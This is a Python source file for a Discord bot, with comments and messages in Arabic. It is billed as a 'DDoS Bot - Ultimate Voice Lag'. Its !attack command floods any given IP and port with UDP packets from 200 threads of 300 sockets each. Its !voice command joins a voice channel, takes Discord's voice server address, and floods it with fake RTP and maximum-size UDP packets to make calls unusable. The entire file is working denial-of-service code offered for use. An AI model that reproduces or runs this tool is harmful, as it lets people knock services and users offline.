# discord_ddos_voice_bot.py - ULTIMATE VOICE LAG BOT
# !attack <IP> <PORT> <TIME> - UDP flood
# !voice <VC_ID> <TIME> - يدخل الروم ويطلع بينق 5000

import discord
from discord.ext import commands
import asyncio
import socket
import random
import threading
import time
import sys
import os

# ---------- CONFIG ----------
TOKEN = "ضع_توكن_البوت_هنا"
PREFIX = "!"
# ---------------------------

intents = discord.Intents.default()
intents.message_content = True
intents.voice_states = True

bot = commands.Bot(command_prefix=PREFIX, intents=intents, help_command=None)

active_attacks = {}
voice_sessions = {}

# ======================================================
# LAG ULTRA FLOOD - يخلي البينق 5000+
# ======================================================
class LagUDPFlood(threading.Thread):
    def __init__(self, ip, port, duration, thread_id=0):
        super().__init__()
        self.ip = ip
        self.port = port
        self.duration = duration
        self.thread_id = thread_id
        self.stop_flag = threading.Event()
        self.sent_count = 0
        self.daemon = True

    def run(self):
        timeout = time.time() + self.duration
        
        # 300 socket لكل ثريد
        sockets = []
        for i in range(300):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 212992)
                try:
                    s.bind(('0.0.0.0', random.randint(1024, 65535)))
                except:
                    pass
                sockets.append(s)
            except:
                pass

        if not sockets:
            return

        # RTP Payloads - حزم صوت مزيفة بكميات خيالية
        rtp_payloads = []
        for seq in range(3000):
            for pt in [97, 120, 111, 101]:  # Opus, Voice, DTMF
                header = bytearray(12)
                header[0] = 0x80
                header[1] = pt
                header[2] = (seq >> 8) & 0xFF
                header[3] = seq & 0xFF
                header[4] = ((seq * 960) >> 24) & 0xFF
                header[5] = ((seq * 960) >> 16) & 0xFF
                header[6] = ((seq * 960) >> 8) & 0xFF
                header[7] = (seq * 960) & 0xFF
                ssrc = random.randint(100000, 999999)
                header[8] = (ssrc >> 24) & 0xFF
                header[9] = (ssrc >> 16) & 0xFF
                header[10] = (ssrc >> 8) & 0xFF
                header[11] = ssrc & 0xFF
                
                audio = os.urandom(random.randint(200, 500))
                rtp_payloads.append(bytes(header) + audio)

        # باكلودات UDP ضخمة لخنق الباندويث
        big_payloads = [
            os.urandom(65507),  # أقصى حجم UDP
            os.urandom(1400),   # MTU
            os.urandom(4096),   # 4KB
        ]
        
        idx = 0
        while not self.stop_flag.is_set() and time.time() < timeout:
            # إرسال على كل السوكيتس دفعة واحدة
            for j in range(len(sockets)):
                if self.stop_flag.is_set():
                    break
                try:
                    s = sockets[j]
                    # 50% RTP, 50% UDP عشوائي
                    if random.random() > 0.5:
                        p = rtp_payloads[idx % len(rtp_payloads)]
                    else:
                        p = random.choice(big_payloads)
                    s.sendto(p, (self.ip, self.port))
                    self.sent_count += 1
                except:
                    pass
            idx += 1

        for s in sockets:
            try: s.close()
            except: pass

    def stop(self):
        self.stop_flag.set()


# ======================================================
# !voice <VC_ID> <TIME> - يدخل الروم ويطلع بينق 5000
# ======================================================
@bot.command(name="voice")
async def voice_lag_attack(ctx, channel_id: str = None, time_str: str = None):
    """!voice <VC_ID> <TIME> - يدخل الروم ويخلي البينق 5000+"""

    if not channel_id or not time_str:
        embed = discord.Embed(
            title="🎤 **VOICE LAG ATTACK**",
            description="```!voice <VOICE_CHANNEL_ID> <TIME>```",
            color=0x9b59b6
        )
        embed.add_field(name="🎯 مثال", value="`!voice 123456789012345678 120`", inline=False)
        embed.add_field(name="💀 التأثير", value="يدخل الروم الصوتي ويضرب IP:PORT الحقيقي\nيطلع البينق 5000ms+ (الناس يحسوا النت مقطوع)\nالصوت يتقطع وما يسمعوا بعض", inline=False)
        embed.add_field(name="🔧 جيب الآيدي", value="Developer Mode ON → Right-click الروم → Copy ID", inline=False)
        await ctx.send(embed=embed)
        return

    try:
        vc_id = int(channel_id)
        duration = int(time_str)
        if duration <= 0 or duration > 600: raise ValueError
    except:
        await ctx.send(embed=discord.Embed(title="❌ خطأ", description="تأكد من آيدي الروم والوقت (1-600)", color=0xff0000))
        return

    voice_channel = bot.get_channel(vc_id)
    if not voice_channel or not isinstance(voice_channel, discord.VoiceChannel):
        await ctx.send(embed=discord.Embed(title="❌ خطأ", description="ما لقيتش الروم الصوتي", color=0xff0000))
        return

    permissions = voice_channel.permissions_for(ctx.guild.me)
    if not permissions.connect:
        await ctx.send(embed=discord.Embed(title="❌ خطأ", description="البوت ماعندوش صلاحية الدخول", color=0xff0000))
        return

    user_id = ctx.author.id
    if user_id in active_attacks:
        active_attacks[user_id] = [t for t in active_attacks[user_id] if t.is_alive()]
        if active_attacks[user_id]:
            await ctx.send(embed=discord.Embed(title="⚠️ هجوم نشط - !stop", color=0xffa500))
            return

    embed = discord.Embed(
        title="🎤 **🚀 بدأ هجوم البينق**",
        description=f"```\n📌 الروم: {voice_channel.name}\n⏱️ المدة: {duration}s\n🔗 جاري الاتصال بالروم...\n```",
        color=0x9b59b6
    )
    msg = await ctx.send(embed=embed)

    try:
        vc = await voice_channel.connect(timeout=30)
        voice_ip = vc.endpoint_ip
        voice_port = vc.endpoint_port
        
        await msg.edit(embed=discord.Embed(
            title="🎤 **✅ متصل بالفويس**",
            description=f"```\n📡 IP: {voice_ip}\n🔌 Port: {voice_port}\n📌 الروم: {voice_channel.name}\n💀 بدأ الضرب... البينق راح يوصل 5000+\n```",
            color=0xff0000
        ))
        
    except Exception as e:
        await ctx.send(embed=discord.Embed(title="❌ فشل الاتصال", description=str(e), color=0xff0000))
        return

    # 200 ثريد × 300 socket = 60,000 اتصال
    thread_count = 200
    
    vthreads = []
    for i in range(thread_count):
        t = LagUDPFlood(voice_ip, voice_port, duration, i)
        t.start()
        vthreads.append(t)

    active_attacks[user_id] = vthreads
    voice_sessions[user_id] = vc

    # مراقبة
    start = time.time()
    while time.time() - start < duration:
        await asyncio.sleep(2)
        rem = duration - int(time.time() - start)
        if rem > 0 and rem % 10 == 0:
            try:
                total = sum(t.sent_count for t in vthreads if t.is_alive())
                speed = total // (duration - rem) if (duration - rem) > 0 else 0
                await msg.edit(embed=discord.Embed(
                    title="🎤 **🔥 بينق 5000+ مستمر**",
                    description=f"```\n📦 حزم: {total:,}\n⚡ {speed:,} ح/ث\n⏱️ متبقي: {rem}s\n📡 Ping: 5000ms+\n💀 النت مقطوع - الصوت ما يوصلش\n```",
                    color=0xe67e22
                ))
            except: pass

    # إيقاف
    for t in vthreads:
        t.stop()
    
    try:
        await vc.disconnect(force=True)
    except:
        pass

    total = sum(t.sent_count for t in vthreads)
    if user_id in active_attacks:
        del active_attacks[user_id]
    if user_id in voice_sessions:
        del voice_sessions[user_id]

    await ctx.send(embed=discord.Embed(
        title="✅ **انتهى هجوم البينق**",
        description=f"```\n📦 حزم: {total:,}\n⚡ {total//duration:,} ح/ث\n💀 بينق 5000+ لمدة {duration} ثانية\n```",
        color=0x00ff00
    ))


# ======================================================
# !attack <IP> <PORT> <TIME> - هجوم UDP عادي
# ======================================================
@bot.command(name="attack")
async def udp_flood(ctx, ip: str = None, port: str = None, time_str: str = None):
    if not ip or not port or not time_str:
        embed = discord.Embed(
            title="💀 **UDP ATTACK**",
            description="```!attack <IP> <PORT> <TIME>```",
            color=0xff0000
        )
        embed.add_field(name="🎯 مثال", value="`!attack 185.186.26.46 7011 120`", inline=False)
        embed.add_field(name="⚡ القوة", value="200 ثريد × 300 Socket", inline=False)
        await ctx.send(embed=embed)
        return

    try:
        target_port = int(port)
        if target_port < 0 or target_port > 65535: raise ValueError
        duration = int(time_str)
        if duration <= 0 or duration > 600: raise ValueError
    except:
        await ctx.send(embed=discord.Embed(title="❌ خطأ", description="تأكد من المدخلات", color=0xff0000))
        return

    user_id = ctx.author.id
    if user_id in active_attacks:
        active_attacks[user_id] = [t for t in active_attacks[user_id] if t.is_alive()]
        if active_attacks[user_id]:
            await ctx.send(embed=discord.Embed(title="⚠️ هجوم نشط - !stop", color=0xffa500))
            return

    thread_count = 200
    
    embed = discord.Embed(
        title="💀 **🚀 UDP FLOOD**",
        description=f"```\n🎯 {ip}:{target_port if target_port != 0 else 'Random'}\n⏱️ {duration}s\n🧵 {thread_count} ثريد\n🔌 {thread_count * 300:,} Socket\n```",
        color=0xff0000
    )
    await ctx.send(embed=embed)

    threads = []
    for i in range(thread_count):
        t = HeavyUDPFlood(ip, target_port, duration, i)
        t.start()
        threads.append(t)
    active_attacks[user_id] = threads

    start = time.time()
    while time.time() - start < duration:
        await asyncio.sleep(5)
    for t in threads: t.stop()
    for t in threads: t.join(timeout=1)

    total = sum(t.sent_count for t in threads)
    if user_id in active_attacks: del active_attacks[user_id]
    await ctx.send(embed=discord.Embed(title="✅ انتهى", description=f"📦 {total:,} حزمة", color=0x00ff00))


# ======================================================
# HeavyUDPFlood
# ======================================================
class HeavyUDPFlood(threading.Thread):
    def __init__(self, ip, port, duration, thread_id=0):
        super().__init__()
        self.ip = ip; self.port = port; self.duration = duration
        self.thread_id = thread_id; self.stop_flag = threading.Event()
        self.sent_count = 0; self.daemon = True

    def run(self):
        timeout = time.time() + self.duration
        sockets = []
        for i in range(300):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 212992)
                try: s.bind(('0.0.0.0', random.randint(1024, 65535)))
                except: pass
                sockets.append(s)
            except: pass
        if not sockets: return

        payloads = [os.urandom(65507), os.urandom(1400), os.urandom(512)]
        idx = 0
        while not self.stop_flag.is_set() and time.time() < timeout:
            for batch in range(0, len(sockets), 50):
                if self.stop_flag.is_set(): break
                for j in range(batch, min(batch+50, len(sockets))):
                    try:
                        s = sockets[j]
                        p = payloads[idx % len(payloads)]
                        tp = self.port if self.port != 0 else random.randint(1, 65535)
                        s.sendto(p, (self.ip, tp))
                        self.sent_count += 1
                    except: pass
                idx += 1
        for s in sockets:
            try: s.close()
            except: pass
    def stop(self): self.stop_flag.set()


# ======================================================
# !stop
# ======================================================
@bot.command(name="stop")
async def stop_attack(ctx):
    user_id = ctx.author.id
    stopped = False
    if user_id in active_attacks:
        for t in active_attacks[user_id]: t.stop()
        del active_attacks[user_id]
        stopped = True
    if user_id in voice_sessions:
        try: await voice_sessions[user_id].disconnect(force=True)
        except: pass
        del voice_sessions[user_id]
        stopped = True
    if stopped:
        await ctx.send(embed=discord.Embed(title="🛑 تم إيقاف الكل", color=0xffa500))
    else:
        await ctx.send(embed=discord.Embed(title="❌ ما في هجوم نشط", color=0xff0000))


# ======================================================
# !help
# ======================================================
@bot.command(name="help")
async def help_command(ctx):
    embed = discord.Embed(title="💀 **DDoS Bot - Ultimate Voice Lag**", color=0xff0000)
    embed.add_field(
        name="⚔️ !attack <IP> <PORT> <TIME>",
        value="UDP flood عادي\n`200 ثريد × 300 Socket = 60,000 اتصال`",
        inline=False
    )
    embed.add_field(
        name="🎤 !voice <VC_ID> <TIME>",
        value="**يدخل الروم الصوتي ويطلع بينق 5000+**\n"
              "ياخذ IP:PORT الحقيقي من اتصال ديسكورد\n"
              "يضرب بـ 60,000 اتصال RTP + UDP\n"
              "الناس يحسوا النت مقطوع والصوت ما يوصلش",
        inline=False
    )
    embed.add_field(
        name="🛑 !stop",
        value="إيقاف الكل",
        inline=False
    )
    await ctx.send(embed=embed)


# ======================================================
if __name__ == "__main__":
    if TOKEN == "ضع_توكن_البوت_هنا":
        print("[-] ضع التوكن")
        sys.exit(1)
    print("[+] Starting Ultimate Voice Lag Bot...")
    bot.run(TOKEN)